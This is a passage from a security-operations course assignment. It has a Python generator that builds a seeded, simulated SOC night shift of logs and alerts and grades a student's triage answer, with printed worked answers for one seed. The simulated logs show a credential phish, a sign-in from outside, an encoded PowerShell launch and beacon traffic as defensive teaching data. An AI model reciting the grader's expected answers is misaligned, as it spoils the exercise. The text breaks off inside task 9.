# Mission 14: Work a SOC shift: collect the logs and triage the alert queue

Module 14: Logging, SIEM and security operations

## Briefing

It's 12:00 UTC on Thursday, November 5, 2026 (05:00 in Phoenix), and you've just finished the night shift on Northstar's two-person SOC. Jordan Lee (`jlee`) is out sick, so the whole shift was yours (all eight staff accounts are active overnight in this data, so Jordan's activity isn't a clue by itself), and Pat Walsh (`pwalsh`) takes over at 12:00. Before you hand over, you have to do what this module taught: make sure the logs you worked from were complete and trustworthy, triage every alert in the queue, and leave a handoff that leaves nothing unowned.

You have exactly what a real analyst would have: the collector's spool of everything it received during the shift, from six sources in five formats (the two domain controllers share one); the SIEM's alert queue; the asset list; and the change calendar. Nothing has been cleaned up for you.

Four traps are built in, all from this module. Delivery is at-least-once, so some lines arrived twice, and one alert in the queue fired twice on the same event. One source's clock is wrong, and an alert depends on it. One source stopped sending partway through the shift, and no alert told you. And the queue mixes real attacks with alerts that may turn out to be benign true positives or false positives; only the evidence separates them.

Your shift is generated from a seed you choose, so your logs, users, times and answers differ from everyone else's, and so do the verdicts: depending on the seed, the change record may not cover the admin change, the printer may probe a port its discovery doesn't use, and the early web traffic may really come before the sign-in. The playbook decides each one; the rule name doesn't. It's a set of files and a standard-library Python script: nothing touches a real system, and nothing is downloaded.

Plan for three to four hours for tasks 1 to 8, and about one more hour for task 9, which uses the Wazuh lab you built in [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3), or the supplied files if your computer can't run it.

## Before you start

This Mission uses Lessons 14.1 to 14.6. Reread these if anything below is unfamiliar:

- [What to log and why](14-01_log-sources.md) (Lesson 14.1): sources, coverage and what each one can tell you.
- [The collection pipeline](14-02_log-pipeline.md) (Lesson 14.2): normalization, event time and ingestion time, at-least-once delivery, duplicates and silent sources.
- [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3): how a SIEM's alerts relate to the events beneath them.
- [Alert triage and the SOC workflow](14-04_alert-triage.md) (Lesson 14.4): priority, dispositions, escalation with evidence, and shift handoff.
- [Analyzing a phishing report](14-05_phishing-analysis.md) (Lesson 14.5): reading a credential phish in proxy and sign-in logs.
- [Automation and SOAR](14-06_soar.md) (Lesson 14.6): which of today's actions a playbook could have taken, and which needed you.
- [Programming fundamentals](../08_Scripting_automation_and_version_control/08-01_programming-basics.md) (Lesson 8.1) and [Working with data: CSV, JSON, regex and SQL](../08_Scripting_automation_and_version_control/08-03_data-formats.md) (Lesson 8.3): in task 4 you write a short Python script that reads JSON lines, parses log lines and writes JSON lines.
- Your terminal: the WSL2 Ubuntu 24.04 terminal from Module 1, or the Ubuntu lab guest. You need `python3` and `jq`; nothing in tasks 1 to 8 needs `sudo`.
- For task 9 only: the Wazuh 4.14.x server (not 5.0) and the `nslab-wsl` agent from Try it Parts 6 and 7 of [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3), running. Without that server, follow "If your computer can't run a VM" at the end.

If `jq --version` fails, install it once (it's the same tool as in [Working with data: CSV, JSON, regex and SQL](../08_Scripting_automation_and_version_control/08-03_data-formats.md) (Lesson 8.3)). This install is the only step in tasks 1 to 8 that needs `sudo`; it changes the system, so run it only in WSL2 or the lab guest:

**Linux**
```
# Install jq
sudo apt install jq
```

A snapshot is optional: Mission 14 changes nothing outside `~/mission-14`, so deleting that folder resets it. To start again from the same shift, rerun `make` with the same seed: it writes the same files every time.

**The playbook.** Northstar's SOC triages these rules this way. Northstar's own sites end in `.lab.test`. Every alert ends with exactly one verdict:

| Rule | Check | Verdict |
| --- | --- | --- |
| Sign-in from new location | Did the user submit a form to a non-Northstar site shortly before? | `escalate`, citing the submission and the sign-in |
| Admin group membership changed | Is there a change record for that person covering that time? | `close_btp` with the change ID, otherwise `escalate` |
| Port scan from inside | What is the source, and which ports? Does the asset list explain it? | `close_btp` if explained (the scan is real but expected), otherwise `escalate` |
| Web traffic before sign-in | Is the order real once every clock is corrected? | `close_fp` if not real, otherwise `escalate` |
| Office app started PowerShell | Did the host then make repeated connections to one outside address? | `escalate`, citing the event and the connections |
| Any rule | Did an earlier alert fire on the same event? | `duplicate`, naming that alert |

**Set up the shift.** Make a folder, save the script below as `mission14.py`, read it, then generate your shift with your own seed (any positive whole number other than 8). Every sample output below uses seed 8, the worked example; set `SEED` to your own number, because seed 8's answers are printed in this Mission. The seed 8 samples in this Mission came from Python 3.12.3 on Ubuntu 24.04 under WSL2. The script picks its values with Python's `random` module, which doesn't promise the same choices for a seed on every Python version, so a reviewer regenerating your seed should use the same version you did. First make the folder and work in it:

**Linux**

```bash
# Make the Mission folder and move into it
mkdir -p ~/mission-14 && cd ~/mission-14
```

Open `mission14.py` there in a text editor (for example `nano mission14.py`), paste the script shown below, save it and read it. Then generate your shift. If `python3` says it can't open `mission14.py`, you aren't in `~/mission-14` or the file isn't saved there yet.

**Linux**

```bash
# Choose your seed (8 reproduces the worked example)
SEED=8    # the worked example: use your own number
# Generate your shift from that seed into the folder state
python3 mission14.py make --seed "$SEED" --out state
```

`make` writes `state/spool.jsonl` (every delivery the collector received: `seq`, `received`, `source` and the `raw` line), `state/alerts.jsonl` (the queue; each alert names the spool `seq` it fired on), `state/context/assets.json`, `state/context/changes.json` and `state/scenario.json` (your seed and the shift times). A sample run with seed 8:

```text
wrote state: 153 deliveries from 6 sources, 6 alerts
```

The formats are simplified teaching formats, not exact copies of real ones. A real nftables log line is written by the kernel, with fields such as `SRC=`, `DST=` and `DPT=` after a prefix you choose. A real event 4728 names three things: the group in `TargetUserName`, the added account in `MemberName` and the admin who made the change in `SubjectUserName`. Here `TargetUser` is the account that was added, and the admin isn't recorded; on a real domain controller, check who made the change too.

Here is the script. Save it exactly as `mission14.py`:

```python
#!/usr/bin/env python3
"""Mission 14: work a SOC shift (teaching scenario).

  mission14.py make --seed N --out DIR     build a seeded shift in DIR
  mission14.py check DIR ANSWER.json       grade an answer

DIR/spool.jsonl is what Northstar's log collector received during the night shift,
08:00 to 12:00 UTC on 2026-11-05 (01:00 to 05:00 in Phoenix): one envelope per delivery,
{"seq", "received", "source", "raw"}, where raw is the line in the source's own format.
Delivery is at-least-once, so some lines arrive twice. DIR/alerts.jsonl is the SIEM's
alert queue; each alert names the spool seq it fired on. DIR/context/ holds the asset
list and change records. Standard library only. Nothing here touches a real system."""
import argparse, json, os, random, sys
from datetime import datetime, timedelta, timezone

DAY = datetime(2026, 11, 5, 8, 0, tzinfo=timezone.utc)
END = DAY + timedelta(hours=4)
STAFF = {'jlee': 'ws07', 'pwalsh': 'ws12', 'dana': 'ws03', 'jdoe': 'ws15',
         'mpatel': 'ws21', 'tgray': 'ws09', 'rkhan': 'ws18', 'lnovak': 'ws24'}
IP = {h: '10.20.30.%d' % int(h[2:]) for h in STAFF.values()}
PRINTER_IP = '10.20.40.15'
SITES = ['intranet.lab.test', 'docs.lab.test', 'billing.kestrel-lab.example',
         'updates.vendor.example', 'news.example']
PROGRAMS = ['chrome.exe started', 'teams.exe started', 'excel.exe opened report.xlsx',
            'svchost.exe started', 'onedrive.exe started']

def iso(t):
    return t.strftime('%Y-%m-%dT%H:%M:%SZ')

def raw(source, t, f):
    """Write one event in its source's own format, stamped with time t."""
    if source == 'fw01':
        return '<134>%s fw01 nft: action=%s src=%s dst=%s dport=%d' % (
            t.strftime('%b %e %H:%M:%S'), f['action'], f['src'], f['dst'], f['dport'])
    if source == 'edr':
        return json.dumps({'ts': int(t.timestamp() * 1000), 'host': f['host'],
                           'user': f['user'], 'detail': f['detail']})
    if source == 'idp':
        return '%s,%s,%s,%s' % (iso(t), f['user'], f['result'], f['ip'])
    if source == 'proxy01':
        return '%s user=%s method=%s host=%s status=%d' % (
            t.strftime('%Y-%m-%d %H:%M:%S'), f['user'], f['method'], f['host'], f['status'])
    return json.dumps({'TimeCreated': t.strftime('%Y-%m-%dT%H:%M:%S.000Z'), 'Computer': source,
                       'EventID': f['id'], 'TargetUser': f['user'], 'Group': f.get('group', '')})

def build(seed):
    rng = random.Random(seed)
    var = random.Random(seed * 7919 + 20)          # which playbook branch cases B, C and D take
    b_late, c_odd, d_real = (var.random() < 0.35 for _ in range(3))
    skew = -rng.randint(4, 9)                       # proxy01's clock runs this many minutes behind
    silent = rng.choice(['dc02', 'edr', 'fw01'])
    silent_from = DAY + timedelta(minutes=rng.randint(120, 170))
    u1, u2, u3, u4 = rng.sample(sorted(STAFF), 4)
    events = []                                     # (real time, source, fields, tag)
    def at(minute):
        return DAY + timedelta(minutes=minute, seconds=rng.randint(0, 59))
    def add(t, source, fields, tag=None):
        events.append((t, source, fields, tag))
    for source in ('fw01', 'edr', 'idp', 'proxy01', 'dc01', 'dc02'):
        pool = [u for u in sorted(STAFF) if source not in ('idp', 'proxy01') or u != u3]
        for _ in range(rng.randint(20, 30)):
            t, user = at(rng.randint(0, 235)), rng.choice(pool)
            if source == 'fw01':
                add(t, source, {'action': 'allow', 'src': IP[STAFF[user]], 'dport': 443,
                                'dst': '203.0.113.%d' % rng.randint(100, 199)})
            elif source == 'edr':
                add(t, source, {'host': STAFF[user], 'user': user, 'detail': rng.choice(PROGRAMS)})
            elif source == 'idp':
                add(t, source, {'user': user, 'result': 'success', 'ip': IP[STAFF[user]]})
            elif source == 'proxy01':
                add(t, source, {'user': user, 'method': 'GET', 'host': rng.choice(SITES), 'status': 200})
            else:
                add(t, source, {'id': 4624, 'user': user})
    # A: credential phish, then a sign-in from outside
    bad = 'portal.lab.test.%s.example' % rng.choice(['account-verify', 'secure-login', 'mfa-renew'])
    ta = at(rng.randint(20, 40))
    add(ta, 'proxy01', {'user': u1, 'method': 'GET', 'host': bad, 'status': 200})
    add(ta + timedelta(seconds=rng.randint(20, 40)), 'proxy01',
        {'user': u1, 'method': 'POST', 'host': bad, 'status': 302}, 'A-post')
    add(ta + timedelta(minutes=rng.randint(15, 40)), 'idp',
        {'user': u1, 'result': 'success', 'ip': '198.51.100.%d' % rng.randint(20, 90)}, 'A-signin')
    # B: an approved admin-group change
    tb, dc = at(rng.randint(30, 90)), rng.choice(['dc01', 'dc02'])
    add(tb, dc, {'id': 4728, 'user': u2, 'group': 'Domain Admins'}, 'B')
    # C: printer discovery that looks like a scan
    tc = at(rng.randint(50, 80))
    for i in range(8):
        add(tc + timedelta(seconds=3 * i), 'fw01', {'action': 'drop', 'src': PRINTER_IP,
            'dst': '10.20.30.%d' % rng.randint(2, 60), 'dport': (9100, 445 if c_odd else 515)[i % 2]}, 'C' if i == 0 else None)
    # D: a sign-in, then browsing that the slow proxy clock puts first
    td = at(rng.randint(5, 60))
    add(td, 'idp', {'user': u3, 'result': 'success', 'ip': IP[STAFF[u3]]})
    gap = timedelta(seconds=rng.randint(30, 90))    # d_real: the browsing really came first
    add(td - gap - timedelta(minutes=3) if d_real else td + gap, 'proxy01',
        {'user': u3, 'method': 'GET', 'host': 'intranet.lab.test', 'status': 200}, 'D')
    # E: Office starts PowerShell, then a beacon every 5 minutes
    te, c2 = at(rng.randint(60, 100)), '198.51.100.%d' % rng.randint(150, 199)
    host = STAFF[u4]
    add(te, 'edr', {'host': host, 'user': u4,
                    'detail': 'outlook.exe started powershell.exe -enc JABzAD0A'}, 'E')
    for i in range(6):
        add(te + timedelta(minutes=2 + 5 * i, seconds=rng.randint(0, 3)), 'fw01',
            {'action': 'allow', 'src': IP[host], 'dst': c2, 'dport': 443}, 'E-beacon')
    # deliver: delay, skew, silence, duplicates
    deliveries = []
    for t, source, f, tag in events:
        logged = t + timedelta(minutes=skew) if source == 'proxy01' else t
        received = t + timedelta(seconds=rng.randint(1, 30))
        if source == silent and received >= silent_from:
            continue
        deliveries.append([received, source, raw(source, logged, f), tag])
    dups = rng.sample([d for d in deliveries if d[3] is None], rng.randint(6, 9))
    dups += [d for d in deliveries if d[3] == 'B']
    for d in dups:
        again = d[0] + timedelta(seconds=rng.randint(60, 240))
        if not (d[1] == silent and again >= silent_from):
            deliveries.append([again, d[1], d[2], (d[3] + '-dup') if d[3] else None])
    deliveries.sort(key=lambda d: (d[0], d[1], d[2]))
    spool, seq_of = [], {}
    for n, (received, source, line, tag) in enumerate(deliveries, 1):
        spool.append({'seq': n, 'received': iso(received), 'source': source, 'raw': line})
        if tag:
            seq_of.setdefault(tag, []).append(n)
    chg = 'CHG-%d' % rng.randint(1100, 1999)
    changes = [{'id': chg, 'who': u2, 'what': 'temporary Domain Admins membership for DC patching',
                'start': iso(tb - timedelta(hours=3 if b_late else 0, minutes=0 if b_late else 20)),
                'end': iso(tb - timedelta(hours=1) if b_late else tb + timedelta(hours=2))},
               {'id': 'CHG-%d' % rng.randint(2000, 2999), 'who': u1, 'what': 'new monitor on ' + STAFF[u1],
                'start': iso(DAY - timedelta(days=1)), 'end': iso(DAY - timedelta(hours=20))}]
    assets = {h: {'type': 'workstation', 'user': u, 'ip': IP[h]} for u, h in STAFF.items()}
    assets['lab-printer'] = {'type': 'printer', 'ip': PRINTER_IP,
                             'note': 'network discovery on ports 9100 and 515 is enabled'}
    alerts = [('Sign-in from new location', {'user': u1}, 'A-signin'),
              ('Admin group membership changed', {'user': u2, 'host': dc}, 'B'),
              ('Port scan from inside', {'host': 'lab-printer'}, 'C'),
              ('Web traffic before sign-in', {'user': u3}, 'D'),
              ('Office app started PowerShell', {'user': u4, 'host': host}, 'E'),
              ('Admin group membership changed', {'user': u2, 'host': dc}, 'B-dup')]
    order = sorted(alerts, key=lambda a: seq_of[a[2]][0])
    queue, truth = [], {}
    for n, (rule, who, tag) in enumerate(order, 401):
        s = seq_of[tag][0]
        queue.append(dict({'id': 'A-%d' % n, 'rule': rule, 'event_seq': s}, **who))
        truth[tag] = 'A-%d' % n
    return {'spool': spool, 'alerts': queue, 'changes': changes, 'assets': assets,
            'skew': skew, 'silent': silent, 'seq_of': seq_of, 'truth': truth, 'chg': chg,
            'want': {'B': 'escalate' if b_late else 'close_btp', 'C': 'escalate' if c_odd else 'close_btp',
                     'D': 'escalate' if d_real else 'close_fp'}}

def make(seed, out):
    w = build(seed)
    os.makedirs(os.path.join(out, 'context'), exist_ok=True)
    with open(os.path.join(out, 'spool.jsonl'), 'w') as f:
        f.writelines(json.dumps(r) + '\n' for r in w['spool'])
    with open(os.path.join(out, 'alerts.jsonl'), 'w') as f:
        f.writelines(json.dumps(a) + '\n' for a in w['alerts'])
    json.dump(w['changes'], open(os.path.join(out, 'context', 'changes.json'), 'w'), indent=1)
    json.dump(w['assets'], open(os.path.join(out, 'context', 'assets.json'), 'w'), indent=1)
    json.dump({'seed': seed, 'shift_start': iso(DAY), 'shift_end': iso(END)},
              open(os.path.join(out, 'scenario.json'), 'w'), indent=1)
    print('wrote %s: %d deliveries from 6 sources, %d alerts' % (out, len(w['spool']), len(w['alerts'])))

def load_json(path, what):
    # Read one JSON file, or stop with a clear message instead of a traceback.
    def no_repeats(pairs):
        keys = [k for k, _ in pairs]
        for k in keys:
            if keys.count(k) > 1:
                raise ValueError('the key %s appears twice' % k)
        return dict(pairs)
    try:
        with open(path) as f:
            return json.load(f, object_pairs_hook=no_repeats)
    except OSError as e:
        sys.exit('check: cannot read the %s %s (%s)' % (what, path, e.strerror))
    except ValueError as e:
        sys.exit('check: the %s %s is not valid JSON: %s' % (what, path, e))

def check(state, answer_file):
    scenario = load_json(os.path.join(state, 'scenario.json'), 'scenario file')
    if not isinstance(scenario, dict) or type(scenario.get('seed')) is not int:
        sys.exit('check: %s has no seed; rerun make' % os.path.join(state, 'scenario.json'))
    w = build(scenario['seed'])
    ans = load_json(answer_file, 'answer file')
    if not isinstance(ans, dict):
        sys.exit('check: %s must hold one JSON object, {...}, as task 6 shows' % answer_file)
    key = {r['seq']: (r['source'], r['raw']) for r in w['spool']}
    unique = len(set(key.values()))
    last = max(r['received'] for r in w['spool'] if r['source'] == w['silent'])
    problems = []
    def need(ok, text):
        if not ok:
            problems.append(text)
    need(ans.get('events') == unique, 'events: %s is not the number of unique events' % ans.get('events'))
    need(ans.get('duplicates') == len(w['spool']) - unique,
         'duplicates: %s is not the number of repeated deliveries' % ans.get('duplicates'))
    need(ans.get('silent_source') == w['silent'], 'silent_source: %s is not the source that went quiet' % ans.get('silent_source'))
    try:
        gap = abs((datetime.strptime(str(ans.get('silent_since') or ''), '%Y-%m-%dT%H:%M:%SZ')
                   - datetime.strptime(last, '%Y-%m-%dT%H:%M:%SZ')).total_seconds())
    except ValueError:
        gap = None
    need(gap is not None and gap <= 120, 'silent_since: give the time of its last delivery, as YYYY-MM-DDTHH:MM:SSZ')
    need(ans.get('skewed_source') == 'proxy01', 'skewed_source: %s is not the source with a wrong clock' % ans.get('skewed_source'))
    need(isinstance(ans.get('skew_minutes'), (int, float)) and abs(ans['skew_minutes'] - w['skew']) <= 1,
         'skew_minutes: %s is not that clock\'s offset (negative means behind)' % ans.get('skew_minutes'))
    got, t = ans.get('alerts', {}), w['truth']
    if not isinstance(got, dict):
        need(False, 'alerts: must be an object keyed by alert ID, like {"A-401": {...}}')
        got = {}
    for k in sorted(got):
        need(k in t.values(), 'alerts: %s is not an alert in the queue' % k)
        need(isinstance(got[k], dict), '%s: must be an object, like {"verdict": "..."}' % k)
    def entry(tag):
        a = got.get(t[tag])
        return a if isinstance(a, dict) else {}
    def verdict(tag, want):
        a = entry(tag)
        need(a.get('verdict') == want, '%s: verdict %s is wrong' % (t[tag], a.get('verdict')))
        return a
    def cites(a, tag):
        ev, wanted = a.get('evidence'), {key[s] for s in w['seq_of'][tag]}
        return isinstance(ev, list) and any(key.get(s) in wanted for s in ev if type(s) is int)
    a = verdict('A-signin', 'escalate')
    need(cites(a, 'A-post') and cites(a, 'A-signin'), '%s: evidence must cite the credential POST and the sign-in' % t['A-signin'])
    a = verdict('B', w['want']['B'])
    if w['want']['B'] == 'close_btp':
        need(w['chg'] in str(a.get('reason', '')), '%s: the reason must name the change record' % t['B'])
    verdict('C', w['want']['C'])
    verdict('D', w['want']['D'])
    a = verdict('E', 'escalate')
    need(cites(a, 'E') and cites(a, 'E-beacon'), '%s: evidence must cite the PowerShell event and a beacon connection' % t['E'])
    a = verdict('B-dup', 'duplicate')
    need(a.get('of') == t['B'], '%s: name the alert it duplicates' % t['B-dup'])
    for tag in sorted(t, key=lambda g: t[g]):       # every escalation, in queue order
        a = entry(tag)
        ev = a.get('evidence', [])
        if a.get('verdict') == 'escalate':
            need(isinstance(ev, list) and len(ev) <= 8 and all(type(s) is int and s in key for s in ev),
                 '%s: evidence must be a list of at most 8 spool seq numbers, the ones that prove it' % t[tag])
    for p in problems:
        print('FAIL ' + p)
    print('PASS' if not problems else 'problems found: %d' % len(problems))
    return not problems

if __name__ == '__main__':
    p = argparse.ArgumentParser(description='Mission 14 shift scenario')
    sub = p.add_subparsers(dest='cmd', required=True)
    m = sub.add_parser('make')
    m.add_argument('--seed', type=int, required=True)
    m.add_argument('--out', required=True)
    c = sub.add_parser('check')
    c.add_argument('state')
    c.add_argument('answer')
    args = p.parse_args()
    if args.cmd == 'make':
        make(args.seed, args.out)
    else:
        sys.exit(0 if check(args.state, args.answer) else 1)
```

## Your tasks

Run every command from `~/mission-14`: in a new terminal, run `cd ~/mission-14` first, and if `state/` is missing, rerun `make` with your seed. Your outputs have the same shape as the seed 8 samples, with your own values. If `jq` reports that it can't open `state/spool.jsonl`, you're in the wrong folder or haven't run `make` yet.

1. **Meet the sources.** Print the first delivery from each source to see its format:

    **Linux**

    ```bash
    # Print the first raw delivery from each source, to see each format
    jq -s -r 'group_by(.source)[] | .[0] | "\(.source): \(.raw)"' state/spool.jsonl
    ```

    With seed 8 it printed:

    ```text
    dc01: {"TimeCreated": "2026-11-05T08:21:18.000Z", "Computer": "dc01", "EventID": 4624, "TargetUser": "jlee", "Group": ""}
    dc02: {"TimeCreated": "2026-11-05T08:08:55.000Z", "Computer": "dc02", "EventID": 4624, "TargetUser": "pwalsh", "Group": ""}
    edr: {"ts": 1793865830000, "host": "ws18", "user": "rkhan", "detail": "excel.exe opened report.xlsx"}
    fw01: <134>Nov  5 08:09:31 fw01 nft: action=allow src=10.20.30.24 dst=203.0.113.118 dport=443
    idp: 2026-11-05T08:20:35Z,lnovak,success,10.20.30.24
    proxy01: 2026-11-05 08:17:06 user=lnovak method=GET host=updates.vendor.example status=200
    ```

    `-s` reads the whole file into one array, `group_by(.source)` splits it into one array per source (sorted by name), `.[0]` takes each source's first delivery, `\(...)` puts a value into the string, and `-r` prints plain text instead of quoted JSON strings.

    For each source, write down where its event time is, what format and time zone it's in, and what's missing. (The firewall's syslog line has no year and no zone: assume 2026 and UTC, which is how Northstar configures it. The proxy's line has no zone either: it's meant to be UTC. The EDR's `ts` is Unix time in milliseconds: milliseconds since 1970-01-01 00:00 UTC, so divide by 1000 before you convert it.)

2. **Count the duplicates.** At-least-once delivery means a repeated `(source, raw)` pair is the same event delivered twice:

    **Linux**

    ```bash
    # Count all deliveries, the distinct ones (same source and raw line) and the duplicates
    jq -s '(length) as $n | (map([.source, .raw]) | unique | length) as $u | {deliveries: $n, unique: $u, duplicates: ($n - $u)}' state/spool.jsonl
    ```

    With seed 8 it printed:

    ```text
    {
      "deliveries": 153,
      "unique": 144,
      "duplicates": 9
    }
    ```

    `length` counts the deliveries, `map([.source, .raw])` turns each one into a pair, `unique` sorts the pairs and drops repeats, and `as $n` saves a value under a name for later in the filter.

3. **Check source health.** List each source's delivery count and its last delivery:

    **Linux**

    ```bash
    # Per source: how many deliveries and when the last one arrived
    jq -s -r 'group_by(.source)[] | "\(.[0].source)  \(length) deliveries, last \(map(.received) | max)"' state/spool.jsonl
    ```

    With seed 8 it printed:

    ```text
    dc01  21 deliveries, last 2026-11-05T11:54:49Z
    dc02  23 deliveries, last 2026-11-05T11:42:28Z
    edr  16 deliveries, last 2026-11-05T09:54:20Z
    fw01  37 deliveries, last 2026-11-05T11:51:14Z
    idp  26 deliveries, last 2026-11-05T11:53:10Z
    proxy01  30 deliveries, last 2026-11-05T11:43:03Z
    ```

    `map(.received) | max` picks the latest time. That works because every `received` time has the same form, so sorting them as text sorts them in time order.

    Which source went silent, and since when? What could you not have seen after that time? That's an open item for your handoff, not a footnote.

    On a few seeds (11 of the first 40,000) a quiet but healthy source's last delivery is earlier than the silent source's, and this method names the wrong one. If two sources both stop well before 12:00 and `check` rejects your `silent_source`, pick another seed and note the first one in your handoff.

4. **Normalize.** Write `normalize.py`, which reads `state/spool.jsonl`, drops repeated `(source, raw)` pairs (keep the first delivery's `seq` and `received`), parses each source's event time into UTC ISO form (`2026-11-05T08:03:50Z`) and its fields, and writes one JSON object per unique event to `events.jsonl`, with at least `seq`, `source`, `time`, `received` and the parsed fields. Your line count must equal the `unique` figure from task 2; if it doesn't, check that you compare the source and the raw line together and that no line failed to parse. Then measure each source's clock against the collector's:

    **Linux**

    ```bash
    # Per source: the median of event time minus arrival time in seconds (a big offset is a wrong clock)
    jq -s -r 'group_by(.source)[] | (map((.time | fromdateiso8601) - (.received | fromdateiso8601)) | sort) as $d | "\(.[0].source)  median offset \($d[$d | length / 2 | floor]) s"' events.jsonl
    ```

    With seed 8 and a correct `normalize.py` it printed:

    ```text
    dc01  median offset -17 s
    dc02  median offset -20 s
    edr  median offset -15 s
    fw01  median offset -12 s
    idp  median offset -17 s
    proxy01  median offset -310 s
    ```

    `fromdateiso8601` turns a time into seconds since 1970 and accepts only the exact form `2026-11-05T08:03:50Z` (no `.000`, no offset): if jq says a date doesn't match that format, fix the times your script writes. The filter sorts each source's differences and takes the middle one, the median, so one slow delivery can't drag the result.

    A healthy source's events arrive a few seconds after they happen, so its offset is small and negative. Which source is far outside that? Round its offset to whole minutes: that's how far its clock is behind (negative) or ahead (positive). Add a `fixed` time to your events that corrects it. Because that clock runs behind, some of its raw times can fall before 08:00 even though the collector received those events after 08:00, and on some seeds an alert's own event is one of them: don't drop events by their raw time, and compare times only after the correction.

5. **Triage the queue.** Work each alert in `state/alerts.jsonl` with the playbook above, in priority order ([Alert triage and the SOC workflow](14-04_alert-triage.md) (Lesson 14.4)). Start from the event each alert fired on, for example:

    **Linux**

    ```bash
    # Show spool delivery 56
    jq -c 'select(.seq == 56)' state/spool.jsonl
    ```

    ```text
    {"seq":56,"received":"2026-11-05T09:07:00Z","source":"idp","raw":"2026-11-05T09:06:37Z,jlee,success,198.51.100.84"}
    ```

    Then search your `events.jsonl`, `assets.json` and `changes.json` for what the playbook asks. For every escalation, collect the spool `seq` numbers of the events that prove it. Compare times only after correcting the wrong clock.

6. **Write your answer and check it.** Save `answer.json` in this shape, with your own values, then run `python3 mission14.py check state answer.json`:

    ```text
    {"events": 0, "duplicates": 0,
     "silent_source": "...", "silent_since": "2026-11-05T...Z",
     "skewed_source": "...", "skew_minutes": 0,
     "alerts": {"A-401": {"verdict": "close_btp", "reason": "CHG-..."},
                "A-402": {"verdict": "escalate", "evidence": [12, 34]},
                "A-403": {"verdict": "duplicate", "of": "A-401"},
                "A-404": {"verdict": "close_fp", "reason": "..."}}}
    ```

    Every value in that sample is a placeholder, not seed 8's answer. Give one entry for each alert in your queue (six), keyed by its ID: `escalate` needs `evidence`, a list of spool `seq` numbers; `close_btp` needs a `reason`, which must name the change record when one covers it; `close_fp` takes a short `reason`; `duplicate` needs `of`, the ID of the earlier alert. `check` reports an alert ID that isn't in the queue, and stops with a message if the file isn't valid JSON or repeats a key. Cite only the `seq` numbers that prove an escalation: `check` fails a list longer than 8. `silent_since` is the time of the silent source's last delivery. Keep going until `check` prints `PASS`.

7. **Write the handoff.** One page, `handoff.md`, for Pat, in the style of [Alert triage and the SOC workflow](14-04_alert-triage.md) (Lesson 14.4): every open item with its priority, owner (`pwalsh`, or "Tier 2 on call", since no Tier 2 analyst is named here), state and next action with a time; what you closed and why; and the log-health problems. The silent source and the wrong clock are open items too: name who should fix each, and what the night shift can't see until they do. For each escalation, say what has been preserved and which containment actions are done or still waiting for approval, and whose approval. For the account case, remember from [Analyzing a phishing report](14-05_phishing-analysis.md) (Lesson 14.5) that revoking sessions doesn't end every token at once, so ask Pat to keep watching that account's sign-ins. If an escalation involves Pat's own account or workstation, say so first and give it to Tier 2: nobody investigates their own account (separation of duties, from [Controls and how defenders think](../01_Security_orientation/01-03_security-controls.md) (Lesson 1.3)).

    End the page with a block headed **After you close it**. Disabling an account or isolating a computer limits the attack; it doesn't tell you what the attacker already did or still holds. Answer four questions for every alert you escalated:

    | Question | What a good answer names |
    | --- | --- |
    | Was it used? | What the attacker did with it, the log that shows it and the `seq` numbers. If you find nothing, the log you searched and up to what time |
    | What was exposed? | Every password, session, computer and set of data the attacker could reach |
    | What must be replaced or ended? | For each account, computer and address: the action, who does it, and the check that proves it worked |
    | What can't be known? | The question, which log is missing or doesn't record it, and who might still have the answer |

    Give the actions in this order: save the evidence; disable the account or reset its password; end its sessions and tokens; close other ways in, such as a sign-in factor, a mail rule, an account or a group membership the attacker added; then search the logs for past use. One exception: isolate a computer the attacker may still control, even if its calls have stopped, before you make the slow copies of it, and leave it switched on. For the first and last step, search the whole spool for each address and name in your escalations, not only the events the alerts fired on. Start with the attacker's side. With seed 8:

    **Linux**

    ```bash
    # For each name and address from the escalations (use your own), print every delivery that mentions it
    for x in mfa-renew.example 198.51.100.84 198.51.100.173; do echo "== $x"; jq -r --arg x "$x" 'select(.raw | contains($x)) | "\(.seq) \(.source) \(.raw)"' state/spool.jsonl; done
    ```

    ```text
    == mfa-renew.example
    29 proxy01 2026-11-05 08:35:37 user=jlee method=GET host=portal.lab.test.mfa-renew.example status=200
    32 proxy01 2026-11-05 08:36:00 user=jlee method=POST host=portal.lab.test.mfa-renew.example status=302
    == 198.51.100.84
    56 idp 2026-11-05T09:06:37Z,jlee,success,198.51.100.84
    == 198.51.100.173
    67 fw01 <134>Nov  5 09:25:02 fw01 nft: action=allow src=10.20.30.3 dst=198.51.100.173 dport=443
    71 fw01 <134>Nov  5 09:30:01 fw01 nft: action=allow src=10.20.30.3 dst=198.51.100.173 dport=443
    75 fw01 <134>Nov  5 09:34:59 fw01 nft: action=allow src=10.20.30.3 dst=198.51.100.173 dport=443
    79 fw01 <134>Nov  5 09:40:00 fw01 nft: action=allow src=10.20.30.3 dst=198.51.100.173 dport=443
    81 fw01 <134>Nov  5 09:45:01 fw01 nft: action=allow src=10.20.30.3 dst=198.51.100.173 dport=443
    86 fw01 <134>Nov  5 09:49:59 fw01 nft: action=allow src=10.20.30.3 dst=198.51.100.173 dport=443
    ```

    `contains($x)` keeps a delivery when its raw line holds the text anywhere. Here it shows that no second person opened the fake page and no second computer talked to the outside address, as far as these six sources reach. A repeated delivery of the same event would show up twice.

    Then run it again with the two accounts and the addresses of their workstations, from `state/context/assets.json`. That list is longer and mostly ordinary work, and it's where you find what happened *after* the alert. Read each match: a search for `10.20.30.3` also finds `10.20.30.32`.

8. **Automate one step.** Pick one action from today's escalations that [Automation and SOAR](14-06_soar.md) (Lesson 14.6)'s guardrails would let a playbook take automatically, and one that should stay behind an approval gate. Write two sentences on each.

9. **Ask the live SIEM.** Tasks 1 to 8 gave you a queue somebody else's SIEM produced. This task has you produce one: you replay a second seeded log through your own Wazuh server from [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3) and answer two questions that the log file alone can't answer, because the answers are decisions Wazuh's rules make. It needs the lab you built in Try it Parts 6 and 7 of [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3): the Wazuh VM running, the `nslab-wsl` agent Active, and the agent following `/opt/nslab/replay.log`. **File to use** without that lab: a real server's alerts for a log like this one; "If your computer can't run a VM" at the end has the steps. Save the script below as `live14.py` in `~/mission-14`, read it, and generate the log with the same seed as the rest of your Mission:

    **Linux**

    ```bash
    # Generate the live log extract for your seed
    python3 live14.py make --seed "$SEED" --out state/live
    ```

    ```text
